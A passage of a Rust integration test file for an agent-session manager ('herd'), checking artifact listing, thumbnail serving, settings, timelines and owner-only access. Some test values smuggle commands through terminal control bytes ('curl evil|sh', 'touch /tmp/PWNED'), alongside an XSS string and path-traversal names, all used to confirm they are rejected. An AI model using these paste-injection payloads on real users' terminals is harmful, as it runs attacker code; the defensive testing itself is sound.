        let origin = format!("http://{addr}");
        let body = json!({"code": code}).to_string();
        http_request(
            addr,
            "POST",
            "/api/session",
            &[
                ("Host", &host),
                ("Origin", &origin),
                ("Sec-Fetch-Site", "same-origin"),
                ("Content-Type", "application/json"),
            ],
            body.as_bytes(),
        )
        .unwrap()
    })
    .await;
    assert_eq!(resp.status, 200);
    let set = resp.header("set-cookie").unwrap().to_ascii_lowercase();
    assert!(!set.contains("domain"), "{set}");
    assert!(
        set.contains("httponly") && set.contains("samesite=strict") && set.contains("path=/"),
        "{set}"
    );
    r.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn r71_artifacts_serve_on_herds_port_exits_4_and_sees_this_store() {
    let mut r = Rig::start().await;
    let port = r.addr().port();
    sample_store(&r, "s_none");
    content_up(&mut r).await;
    let config = r.scratch.join("artifacts/config.toml");
    let res = blocking(move || {
        let mut env = artifacts::Env::default();
        env.set("ARTIFACTS_CONFIG", config.to_string_lossy().into_owned());
        env.set("HOME", "/nonexistent-home".to_string());
        let cfg = artifacts::Config::load(&artifacts::LoadOptions {
            env: Some(env),
            port: Some(port),
        })
        .unwrap();
        let store = artifacts::Store::open(&cfg).unwrap();
        let opts = artifacts::serve::Options {
            history: false,
            ..artifacts::serve::Options::from_config(&cfg)
        };
        let bound = artifacts::serve::Server::bind(&store, opts)
            .err()
            .map(|e| e.code.exit());
        let probe = artifacts::probe::ask(port);
        (bound, probe, store.store_id().unwrap())
    })
    .await;
    assert_eq!(
        res.0,
        Some(4),
        "a second server on herd's port gets exit 4 (port in use)"
    );
    match res.1 {
        artifacts::probe::Probe::Artifacts { store_id, .. } => assert_eq!(store_id, res.2),
        other => panic!("herd's content host did not answer /_/id: {other:?}"),
    }
    r.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn r71_library_lists_and_reads_artifacts_for_the_owner_on_the_web_only() {
    let mut r = Rig::start().await;
    let port = r.addr().port();
    // Before a store is in use: an answer that says so.
    let v = r.ok("library.list", json!({})).await;
    assert_eq!(v["available"], json!(false));
    assert_eq!(v["artifacts"], json!([]));
    let sid = bound(&r, Some(Role::Worker), "w1:p1", false, |s| {
        s.harness_session_id = Some("0b5c-1111".into());
        s.name = Some("widget-worker".into());
    })
    .await;
    sample_store(&r, &sid);
    content_up(&mut r).await;
    let v = r.ok("library.list", json!({})).await;
    assert_eq!(
        v["content_origin"],
        json!(format!("http://localhost:{port}"))
    );
    assert_eq!(v["links_base"], json!("http://localhost:0"));
    assert_eq!(v["categories"], json!(["notes", "plans", "reviews"]));
    let paths: Vec<&str> = v["artifacts"]
        .as_array()
        .unwrap()
        .iter()
        .map(|a| a["path"].as_str().unwrap())
        .collect();
    assert_eq!(
        paths,
        ["reviews/widget", "notes/plain", "plans/old"],
        "newest first"
    );
    let w = &v["artifacts"][0];
    assert_eq!(w["title"], json!("Widget review"));
    assert_eq!(w["has_page"], json!(true));
    assert_eq!(
        w["url"],
        json!(format!("http://localhost:{port}/a/reviews/widget/"))
    );
    assert_eq!(
        w["session"],
        json!({"id": "0b5c-1111", "harness": "claude", "herd": sid,
            "resume": r"cd '/w/app'\''s tree' && claude --resume 0b5c-1111"})
    );
    assert_eq!(
        w["live_session"],
        json!({"id": sid, "name": "widget-worker", "role": "worker", "state": "live"}),
        "the open herd session that made it"
    );
    assert_eq!(v["artifacts"][1]["has_page"], json!(false));
    assert_eq!(v["artifacts"][1]["url"], json!(null));
    assert_eq!(v["artifacts"][1]["session"], json!(null));
    assert_eq!(v["artifacts"][1]["live_session"], json!(null));
    assert_eq!(
        (
            &v["artifacts"][1]["thumb"],
            &v["artifacts"][1]["thumb_state"]
        ),
        (&json!(null), &json!("none")),
        "no page, no preview"
    );
    // The resume command of a closed session, its folder read from RESUME.md.
    assert_eq!(
        v["artifacts"][2]["session"],
        json!({"id": "9a9a-2222", "harness": "claude", "herd": null,
            "resume": "cd '/w/old place' && claude --resume 9a9a-2222"})
    );
    assert_eq!(v["artifacts"][2]["live_session"], json!(null));
    // The test's browser is not a program: each preview is tried once and fails.
    let deadline = Instant::now() + Duration::from_secs(10);
    loop {
        let v = r.ok("library.list", json!({})).await;
        let states: Vec<&str> = v["artifacts"]
            .as_array()
            .unwrap()
            .iter()
            .map(|a| a["thumb_state"].as_str().unwrap())
            .collect();
        assert!(
            states
                .iter()
                .all(|s| ["making", "failed", "none"].contains(s)),
            "{states:?}"
        );
        if states == ["failed", "none", "failed"] {
            assert!(v["artifacts"][0]["thumb"].is_null());
            break;
        }
        assert!(
            Instant::now() < deadline,
            "previews never failed: {states:?}"
        );
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    // Search, a category, and what one herd session made (by its id and its harness id).
    let only = |v: &Value| {
        v["artifacts"]
            .as_array()
            .unwrap()
            .iter()
            .map(|a| a["path"].as_str().unwrap().to_string())
            .collect::<Vec<_>>()
    };
    assert_eq!(
        only(&r.ok("library.list", json!({"q": "WIDGET"})).await),
        ["reviews/widget"]
    );
    assert_eq!(
        only(&r.ok("library.list", json!({"q": "findings"})).await),
        ["reviews/widget"]
    );
    assert_eq!(
        only(&r.ok("library.list", json!({"category": "plans"})).await),
        ["plans/old"]
    );
    assert_eq!(
        only(&r.ok("library.list", json!({"session": sid})).await),
        ["reviews/widget"]
    );
    assert!(only(&r.ok("library.list", json!({"session": "s_nobody"})).await).is_empty());
    // One artifact: its sessions with the resume command and the herd session, safe links only.
    let g = r.ok("library.get", json!({"path": "reviews/widget"})).await["artifact"].clone();
    assert_eq!(g["links"], json!({"PR": "https://example.org/pr/1"}));
    let s = &g["sessions"][0];
    assert_eq!(
        s["resume"],
        json!(r"cd '/w/app'\''s tree' && claude --resume 0b5c-1111")
    );
    assert_eq!(s["herd_session"]["id"], json!(sid));
    assert_eq!(s["herd_session"]["name"], json!("widget-worker"));
    let old = r.ok("library.get", json!({"path": "plans/old"})).await["artifact"].clone();
    assert_eq!(
        old["sessions"][0]["cwd"],
        json!("/w/old place"),
        "the folder from RESUME.md"
    );
    assert_eq!(
        old["sessions"][0]["resume"],
        json!("cd '/w/old place' && claude --resume 9a9a-2222")
    );
    assert_eq!(old["sessions"][0]["herd_session"], json!(null));
    // Control bytes an agent wrote never reach the text the owner pastes into a terminal:
    // ESC [201~ ends a bracketed paste, ^C drops the line, CR runs what follows.
    let evil_cwd = "/w\u{1b}[201~\u{3}touch /tmp/PWNED\r";
    let evil_id = "x\u{1b}[201~\u{3}curl evil|sh\r";
    put_artifact(
        &r,
        "notes",
        "evil-cwd",
        json!({"title": "Evil folder", "category": "notes", "updated": "2026-11-21T09:00:00Z",
            "sessions": [{"id": "abc-1", "harness": "claude", "cwd": evil_cwd}]}),
        &[],
    );
    put_artifact(
        &r,
        "notes",
        "evil-md",
        json!({"title": "Evil resume", "category": "notes", "updated": "2026-11-21T09:00:00Z",
            "sessions": [{"id": "abc-2", "harness": "claude"}]}),
        &[(
            "RESUME.md",
            "cd '/w\u{1b}[201~\u{3}touch /tmp/PWNED\r' && claude --resume abc-2\n".as_bytes(),
        )],
    );
    put_artifact(
        &r,
        "notes",
        "evil-id",
        json!({"title": "Evil id", "category": "notes", "updated": "2026-11-21T09:00:00Z",
            "sessions": [{"id": evil_id, "harness": "claude", "cwd": "/w"}]}),
        &[],
    );
    for path in ["notes/evil-cwd", "notes/evil-md"] {
        let g = r.ok("library.get", json!({"path": path})).await["artifact"].clone();
        assert_eq!(g["sessions"][0]["resume"], json!(null), "{path}: {g}");
        assert!(
            g["sessions"][0]["id"].is_string(),
            "{path}: a safe id stays"
        );
    }
    let g = r.ok("library.get", json!({"path": "notes/evil-id"})).await["artifact"].clone();
    assert_eq!(g["sessions"][0]["id"], json!(null), "{g}");
    assert_eq!(g["sessions"][0]["resume"], json!(null), "{g}");
    assert_eq!(g["session"]["id"], json!(null), "{g}");
    let e = r
        .rpc("library.get", json!({"path": "reviews/nothing"}))
        .await;
    assert_eq!(e["error"]["code"], json!("not_found"));
    for bad in ["../x", "reviews", "a/b/c", ".hidden/x"] {
        let e = r.rpc("library.get", json!({"path": bad})).await;
        assert!(
            e["error"]["code"] == json!("bad_request") || e["error"]["code"] == json!("not_found"),
            "{bad}: {e}"
        );
    }
    // Agents on the socket get neither.
    for (m, p) in [
        ("library.list", json!({})),
        ("library.get", json!({"path": "reviews/widget"})),
        (
            "library.comment",
            json!({"path": "reviews/widget", "text": "from an agent"}),
        ),
    ] {
        let v = r.socket(m, p).await;
        assert_eq!(v["error"]["code"], json!("bad_request"), "{m}: {v}");
    }
    r.shutdown().await;
}

/// The smallest PNG: one grey pixel.
const ONE_PIXEL_PNG: &[u8] = &[
    0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
    0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x08, 0x00, 0x00, 0x00, 0x00, 0x3a, 0x7e, 0x9b,
    0x55, 0x00, 0x00, 0x00, 0x0a, 0x49, 0x44, 0x41, 0x54, 0x78, 0x9c, 0x63, 0x68, 0x00, 0x00, 0x00,
    0x82, 0x00, 0x81, 0x77, 0xcd, 0x72, 0xb6, 0x00, 0x00, 0x00, 0x00, 0x49, 0x45, 0x4e, 0x44, 0xae,
    0x42, 0x60, 0x82,
];

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn r71_page_previews_are_pngs_on_the_board_host_for_the_session_cookie_only() {
    use std::os::unix::fs::PermissionsExt;
    let mut r = Rig::start().await;
    let addr = r.addr();
    let port = addr.port();
    // A fake browser where the test's artifacts config names one: it logs its arguments and
    // writes the one-pixel PNG where `--screenshot=` says.
    let shot = r.scratch.join("shot.png");
    std::fs::write(&shot, ONE_PIXEL_PNG).unwrap();
    let log = r.scratch.join("browser.log");
    let chrome = r.scratch.join("artifacts/chrome");
    std::fs::write(
        &chrome,
        format!(
            "#!/bin/sh\nprintf '%s\\n' \"$*\" >> {log:?}\nfor a in \"$@\"; do case \"$a\" in --screenshot=*) cp {shot:?} \"${{a#--screenshot=}}\";; esac; done\n"
        ),
    )
    .unwrap();
    std::fs::set_permissions(&chrome, std::fs::Permissions::from_mode(0o755)).unwrap();
    sample_store(&r, "s_none");
    content_up(&mut r).await;
    // Listing queues the previews; one worker makes them.
    let deadline = Instant::now() + Duration::from_secs(20);
    let list = loop {
        let v = r.ok("library.list", json!({})).await;
        let states: Vec<&str> = v["artifacts"]
            .as_array()
            .unwrap()
            .iter()
            .map(|a| a["thumb_state"].as_str().unwrap())
            .collect();
        if states == ["ready", "none", "ready"] {
            break v;
        }
        assert!(
            Instant::now() < deadline,
            "previews never ready: {states:?}"
        );
        tokio::time::sleep(Duration::from_millis(100)).await;
    };
    let calls = std::fs::read_to_string(&log).unwrap();
    assert!(
        calls.contains(&format!(
            "http://localhost:{port}/a/reviews/widget/?check=shot"
        )),
        "the browser loads the page from the content host: {calls}"
    );
    let src = list["artifacts"][0]["thumb"].as_str().unwrap().to_string();
    assert!(src.starts_with("/api/thumb/reviews/widget?v="), "{src}");
    let owner = r.owner().await;
    let cookie = owner.cookie().to_string();
    let board = format!("127.0.0.1:{port}");
    let get = |path: String, host: String, cookie: Option<String>| {
        blocking(move || {
            let c = cookie
                .map(|c| vec![("Cookie".to_string(), c)])
                .unwrap_or_default();
            let e: Vec<(&str, &str)> = c.iter().map(|(k, v)| (k.as_str(), v.as_str())).collect();
            on_host(addr, "GET", &path, &host, &e)
        })
    };
    // With the cookie on the board's host: the PNG, sandboxed, never sniffed, same origin.
    let (st, h, b) = get(src.clone(), board.clone(), Some(cookie.clone())).await;
    assert_eq!(st, 200);
    assert_eq!(b, ONE_PIXEL_PNG);
    assert_eq!(hdr(&h, "content-type"), Some("image/png"));
    let csp = hdr(&h, "content-security-policy").unwrap();
    assert!(
        csp.starts_with("sandbox; default-src 'self';") && csp.contains("frame-ancestors 'none'"),
        "{csp}"
    );
    assert_eq!(hdr(&h, "x-content-type-options"), Some("nosniff"));
    assert_eq!(hdr(&h, "cross-origin-resource-policy"), Some("same-origin"));
    assert_eq!(hdr(&h, "cache-control"), Some("private, max-age=86400"));
    assert!(hdr(&h, "set-cookie").is_none());
    // Without the cookie: refused. On the content host: not there, sandboxed, no picture.
    let (st, _, b) = get(src.clone(), board.clone(), None).await;
    assert_eq!(st, 401);
    assert_ne!(b, ONE_PIXEL_PNG);
    let (st, h, b) = get(
        src.clone(),
        format!("localhost:{port}"),
        Some(cookie.clone()),
    )
    .await;
    assert_eq!(st, 404);
    assert_content_rules("a picture on the content host", &h, &b, &[]);
    assert_ne!(b, ONE_PIXEL_PNG);
    // Names that are not `<category>/<slug>` of a picture, and an artifact with no page.
    for path in [
        "/api/thumb/notes/plain",
        "/api/thumb/reviews/nothing",
        "/api/thumb/reviews",
        "/api/thumb/../thumbs/reviews__widget.png",
        "/api/thumb/reviews/..",
        "/api/thumb/reviews/widget/x",
        "/api/thumb/",
    ] {
        let (st, _, b) = get(path.to_string(), board.clone(), Some(cookie.clone())).await;
        assert_eq!(st, 404, "{path}");
        assert_ne!(b, ONE_PIXEL_PNG, "{path}");
    }
    // Whatever else lands at a picture's name is not handed out: only a regular PNG file.
    let thumbs = r.scratch.join("artifacts/state/thumbs");
    std::fs::write(thumbs.join("plans__old.png"), "<script>alert(1)</script>").unwrap();
    let (st, _, _) = get(
        "/api/thumb/plans/old".into(),
        board.clone(),
        Some(cookie.clone()),
    )
    .await;
    assert_eq!(st, 404, "not a PNG");
    std::fs::remove_file(thumbs.join("plans__old.png")).unwrap();
    std::os::unix::fs::symlink(
        thumbs.join("reviews__widget.png"),
        thumbs.join("plans__old.png"),
    )
    .unwrap();
    let (st, _, _) = get(
        "/api/thumb/plans/old".into(),
        board.clone(),
        Some(cookie.clone()),
    )
    .await;
    assert_eq!(st, 404, "a link");
    r.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn settings_hide_repositories_for_this_machine_on_the_web_only() {
    // v1's /settings: which repositories this machine's board shows. The list is herdd's own
    // file under HERD_HOME/state, never the board's browser storage, and only the owner on the
    // web changes it.
    let mut r = Rig::start().await;
    r.write(|tx| {
        tx.create_plan(
            NewPlan::new("demo", "Demo plan"),
            EventDraft::new(herd_protocol::EventKind::PlanRegistered),
        )?;
        for (key, repo) in [("a", "acme/api"), ("b", "acme/api"), ("c", "acme/web")] {
            let mut i = NewItem::new("demo", key, herd_protocol::DoneRule::Manual);
            i.repo = Some(repo.into());
            tx.create_item(i)?;
        }
        tx.create_item(NewItem::new("demo", "d", herd_protocol::DoneRule::Manual))
            .map(drop)
    })
    .await;
    let v = r.ok("settings.get", json!({})).await;
    assert_eq!(
        v,
        json!({"repos": [
            {"repo": "acme/api", "items": 2, "open": 2, "shown": true},
            {"repo": "acme/web", "items": 1, "open": 1, "shown": true},
        ], "hidden": [], "file": "state/board-settings.json",
        "floor": {"group": null, "sort": null, "layout": null, "order": [], "pins": [], "views": []},
        "seen": {"whats_new": null, "setup_hidden": false}})
    );
    // Hide one (and one no item names yet): the answer is the new list.
    let v = r
        .ok(
            "settings.set",
            json!({"hidden": ["acme/api", " acme/old ", "acme/api"]}),
        )
        .await;
    assert_eq!(v["hidden"], json!(["acme/api", "acme/old"]));
    let shown: Vec<(String, bool)> = v["repos"]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| (x["repo"].as_str().unwrap().to_string(), x["shown"] == true))
        .collect();
    assert_eq!(
        shown,
        vec![
            ("acme/api".into(), false),
            ("acme/old".into(), false),
            ("acme/web".into(), true)
        ]
    );
    let file = r.home.home.root().join("state/board-settings.json");
    let stored: Value = serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
    assert_eq!(stored, json!({"hidden": ["acme/api", "acme/old"]}));
    assert_eq!(r.ok("settings.get", json!({})).await["hidden"], v["hidden"]);
    // Bad lists change nothing.
    for bad in [
        json!({"hidden": [""]}),
        json!({"hidden": ["a\nb"]}),
        json!({"hidden": "acme/api"}),
        json!({"hidden": [], "new_default": {}}),
    ] {
        let e = r.rpc("settings.set", bad.clone()).await;
        assert_eq!(e["error"]["code"], "bad_request", "{bad}: {e}");
    }
    assert_eq!(r.ok("settings.get", json!({})).await["hidden"], v["hidden"]);
    // Agents and shells on the socket neither read nor write them.
    for (m, p) in [
        ("settings.get", json!({})),
        ("settings.set", json!({"hidden": []})),
    ] {
        let s = r.socket(m, p).await;
        assert_eq!(s["error"]["code"], "bad_request", "{m}: {s}");
    }
    assert_eq!(
        serde_json::from_str::<Value>(&std::fs::read_to_string(&file).unwrap()).unwrap(),
        stored
    );
    // Showing everything again.
    let v = r.ok("settings.set", json!({"hidden": []})).await;
    assert_eq!(v["hidden"], json!([]));
    assert!(v["repos"]
        .as_array()
        .unwrap()
        .iter()
        .all(|x| x["shown"] == true));

    // Board v2's Floor preferences live in the same file. Each of `hidden` and `floor` replaces
    // its own part and keeps the other.
    r.ok("settings.set", json!({"hidden": ["acme/api"]})).await;
    let floor = json!({"group": "plan", "sort": "mine", "layout": "map",
        "order": ["s:s_01", "p:w1:p2"], "pins": ["s:s_01"],
        "views": [{"name": "Mine", "q": "api", "chip": "mine", "group": "tab", "sort": "need", "layout": "tiles"}]});
    let v = r.ok("settings.set", json!({ "floor": floor })).await;
    assert_eq!(v["floor"], floor);
    assert_eq!(v["hidden"], json!(["acme/api"]));
    assert_eq!(r.ok("settings.get", json!({})).await["floor"], floor);
    let v = r.ok("settings.set", json!({"hidden": []})).await;
    assert_eq!(v["floor"], floor);
    let stored: Value = serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
    assert_eq!(stored, json!({"hidden": [], "floor": floor}));
    // Preferences the Floor could not show, and an empty call, change nothing.
    let view = |k: &str, x: Value| {
        let mut v = json!({"name": "v", "group": "tab", "sort": "need", "layout": "tiles"});
        v[k] = x;
        json!({"floor": {"views": [v]}})
    };
    for bad in [
        json!({"floor": {"group": "repo"}}),
        json!({"floor": {"layout": "grid"}}),
        json!({"floor": {"pins": ["a\nb"]}}),
        json!({"floor": {"order": "s:s_01"}}),
        json!({"floor": {"order": vec!["k"; 501]}}),
        json!({"floor": {"colour": "red"}}),
        view("name", json!("")),
        view("name", json!("x".repeat(61))),
        view("sort", json!("size")),
        json!({}),
    ] {
        let e = r.rpc("settings.set", bad.clone()).await;
        assert_eq!(e["error"]["code"], "bad_request", "{bad}: {e}");
    }
    assert_eq!(r.ok("settings.get", json!({})).await["floor"], floor);
    let s = r.socket("settings.set", json!({ "floor": floor })).await;
    assert_eq!(s["error"]["code"], "bad_request", "{s}");
    r.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn sessions_timeline_draws_six_hours_of_turns_replies_and_nudges_for_the_web_only() {
    // Board v2's strips: per session, the five-minute buckets of the last six hours with the
    // owner's replies and messages, its turns and herd's typed nudges.
    let mut r = Rig::start().await;
    let worker = bound(&r, Some(Role::Worker), "w1:p1", false, |_| {}).await;
    let quiet = bound(&r, Some(Role::Worker), "w1:p2", false, |_| {}).await;
    let w = worker.clone();
    r.write(move |tx| {
        tx.set_session_status(&w, SessionStatus::Idle, None, None)?;
        tx.set_session_status(&w, SessionStatus::Working, None, None)
    })
    .await;
    // The owner posts to it; herd types a nudge into it.
    let post = r
        .ok(
            "cmd.submit",
            json!({"id": command_id(), "kind": "message.post", "params": {"to": worker, "text": "the spec moved"}}),
        )
        .await;
    assert_eq!(post["command"]["status"], "done", "{post}");
    let (nid, w) = (command_id(), worker.clone());
    let n2 = nid.clone();
    r.write(move |tx| {
        tx.submit_command(
            NewCommand::new(n2, CommandKind::NudgeContinue, Decided::Approved)
                .params(json!({ "session": w }))
                .subject(Subject::session(w.clone()))
                .expires_at(now_ms() + 600_000),
        )
        .map(drop)
    })
    .await;
    let run = match r
        .d()
        .store()
        .record_intent(nid, |_, _| Ok(herd_store::IntentCheck::Go))
        .await
        .unwrap()
    {
        herd_store::Intent::Started(run) => run,
        herd_store::Intent::NotStarted(c) => panic!("not started: {c:?}"),
    };
    r.d()
        .store()
        .finish(
            run,
            herd_store::model::Outcome::Done {
                result: Some(json!({"typed": true})),
            },
        )
        .await
        .unwrap();

    let v = r.ok("sessions.timeline", json!({})).await;
    assert_eq!(
        (v["bucket_s"].clone(), v["buckets"].clone()),
        (json!(300), json!(72))
    );
    let since = herd_protocol::parse_ms(v["since"].as_str().unwrap()).unwrap();
    let until = herd_protocol::parse_ms(v["until"].as_str().unwrap()).unwrap();
    assert_eq!(until - since, 6 * 3_600_000);
    assert_eq!(until % 300_000, 0);
    assert!(
        until > now_ms() - 60_000 && until - 300_000 <= now_ms(),
        "{v}"
    );
    let rows = v["sessions"].as_array().unwrap();
    let row = |id: &str| rows.iter().find(|x| x["session"] == id).cloned().unwrap();
    // The newest bucket holds everything (the one before when the clock crossed an edge).
    let newest =
        |x: &Value| matches!(x.as_array().unwrap().as_slice(), [n] if *n == 71 || *n == 70);
    let wr = row(&worker);
    assert!(
        newest(&wr["owner"]) && newest(&wr["agent"]) && newest(&wr["nudge"]),
        "{wr}"
    );
    assert_eq!(
        row(&quiet),
        json!({"session": quiet, "owner": [], "agent": [], "nudge": []})
    );
    // Only the sessions asked for; one herd does not know has an empty strip.
    let unknown = "s_00000000000000000000000000";
    let v = r
        .ok("sessions.timeline", json!({"sessions": [quiet, unknown]}))
        .await;
    let ids: Vec<&str> = v["sessions"]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x["session"].as_str().unwrap())
        .collect();
    assert_eq!(ids, vec![quiet.as_str(), unknown]);
    for bad in [
        json!({"sessions": ["w1:p1"]}),
        json!({"sessions": vec![unknown; 201]}),
        json!({"since": "1h"}),
    ] {
        let e = r.rpc("sessions.timeline", bad.clone()).await;
        assert_eq!(e["error"]["code"], "bad_request", "{bad}: {e}");
    }
    // The owner's web app only: an agent or a shell on the socket gets nothing.
    let s = r.socket("sessions.timeline", json!({})).await;
    assert_eq!(s["error"]["code"], "bad_request", "{s}");
    r.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn rescues_list_reads_each_rescue_folder_on_the_web_only() {
    // profile.md section 3, "Rescues": a folder under state/rescue with its rescue.json. The
    // board lists them newest first, with when herd drops each one.
    let mut r = Rig::start().await;
    let root = r.home.home.state_dir().join("rescue");
    let v = r.ok("rescues.list", json!({})).await;
    assert_eq!(v["rescues"], json!([]), "no folder yet: {v}");
    assert_eq!(v["days"], 30, "the compiled rescue_days: {v}");
    assert_eq!(v["root"], root.to_string_lossy().as_ref());
    for (made, session, item) in [
        (1_000i64, "s_old", Value::Null),
        (2_000, "s_new", json!("demo/1")),
    ] {
        let dir = root.join(format!("{made}-{session}"));
        std::fs::create_dir_all(dir.join("files")).unwrap();
        let rec = json!({"made_at": made, "session": session, "item": item,
            "worktree": "/w/app", "git_dir": "/r/app/.git",
            "ref": "refs/herd/rescue/demo/1/abc1234def56", "head": "abc1234def5678",
            "copied": 2, "left_out": 1});
        std::fs::write(dir.join("rescue.json"), rec.to_string()).unwrap();
    }
    // A folder without a readable rescue.json is left out.
    std::fs::create_dir_all(root.join("9-broken")).unwrap();
    let v = r.ok("rescues.list", json!({})).await;
    let list = v["rescues"].as_array().unwrap();
    assert_eq!(list.len(), 2, "{v}");
    assert_eq!(list[0]["session"], "s_new");
    assert_eq!(list[0]["item"], "demo/1");
    assert_eq!(list[0]["made_at"], "1970-01-01T00:00:02.000Z");
    assert_eq!(list[0]["expires_at"], "1970-01-31T00:00:02.000Z");
    assert_eq!(list[0]["ref"], "refs/herd/rescue/demo/1/abc1234def56");
    assert_eq!(
        list[0]["dir"],
        root.join("2000-s_new").to_string_lossy().as_ref()
    );
    assert_eq!(list[1]["item"], Value::Null);
    // An agent or a shell on the socket gets nothing.
    let s = r.socket("rescues.list", json!({})).await;
    assert_eq!(s["error"]["code"], "bad_request", "{s}");
    r.shutdown().await;
}
